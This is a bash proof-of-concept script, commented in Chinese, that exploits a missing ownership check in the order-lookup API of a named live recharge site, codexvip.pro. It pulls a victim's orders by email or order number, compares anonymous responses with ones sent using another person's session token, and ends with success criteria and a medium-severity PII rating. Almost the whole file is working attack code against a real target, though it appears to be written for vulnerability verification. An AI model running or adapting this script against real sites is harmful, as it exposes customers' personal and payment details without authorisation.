#!/usr/bin/env bash
# codexvip.pro 类（ShipAny 族 Next.js 代充站）POST /api/order/lookup 订单归属校验缺失
# 用法: H=https://<target> EMAIL='<victim@example.com>' bash codexvip_order_lookup_idor.sh
# 只读：仅调用查询接口，零写入、零支付。

set -u
H="${H:-https://codexvip.pro}"
EMAIL="${EMAIL:?set EMAIL=<victim email>}"
ORDER="${ORDER:-}"
SESS="${SESS:-}"
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36}"
J='Content-Type: application/json'
Q() { curl -sS -k -m 20 -A "$UA" -X POST "$H/api/order/lookup" -H "$J" -H "Origin: $H" "$@"; }

echo '=== [1] 匿名按收件邮箱查（主判据） ==='
Q -d "{\"type\":\"contact\",\"query\":\"$EMAIL\"}" -o q1.json -w 'anon contact   %{http_code} %{size_download}B\n'
head -c 600 q1.json; echo
# 期望 200 + {"code":0,...,"orders":[{orderNo,status,amount,productName,paymentProvider,contact,...}]}

echo '=== [2] 同一 body 带上他人会话（判是否按身份过滤） ==='
if [ -n "$SESS" ]; then
  Q -H "Cookie: __Secure-better-auth.session_token=$SESS" \
    -d "{\"type\":\"contact\",\"query\":\"$EMAIL\"}" -o q2.json -w 'with session   %{http_code} %{size_download}B\n'
  cmp -s q1.json q2.json && echo '  => 与匿名响应逐字节相同：查询不按会话身份过滤' \
                         || echo '  => 响应不同：需复核是否做了归属过滤'
else
  echo '  (跳过：SESS 未设；设 SESS=<他人会话 token> 可做差分)'
fi

echo '=== [3] 阴性/自证：同一会话查自己的邮箱应为空集 ==='
if [ -n "$SESS" ] && [ -n "${SELF_EMAIL:-}" ]; then
  Q -H "Cookie: __Secure-better-auth.session_token=$SESS" \
    -d "{\"type\":\"contact\",\"query\":\"$SELF_EMAIL\"}" -o q3.json -w 'self contact   %{http_code} %{size_download}B\n'
  cat q3.json; echo
  # 期望 {"code":0,"message":"ok","data":{"orders":[]}} —— 证明 cookie 被服务端识别采纳
fi

echo '=== [4] 按订单号查（无需 guestAccessToken） ==='
if [ -n "$ORDER" ]; then
  Q -d "{\"type\":\"orderNo\",\"query\":\"$ORDER\"}" -o q4.json -w 'anon orderNo   %{http_code} %{size_download}B\n'
  head -c 400 q4.json; echo
fi

echo
echo '=== 判据与边界 ==='
echo '  成立：200 + code:0 + orders 非空；[1][2] 响应逐字节相同为决定性证据'
echo '  非否定：46B {"orders":[]} 只代表该邮箱在本站无单，换真实下单邮箱复测'
echo '  type 只认全小写 contact / orderNo（CONTACT、orderno → 400 invalid lookup type）'
echo '  参数只认 query（contact= / 数组 / 对象 → 400 query is required）'
echo '  匹配为精确等值（截断、% 通配、订单号改一位均空）⇒ 不可枚举、不可批量拖库'
echo '  返回固定 14 字段，不含 card_key/cdk/guestAccessToken ⇒ 订单 PII 泄露，medium'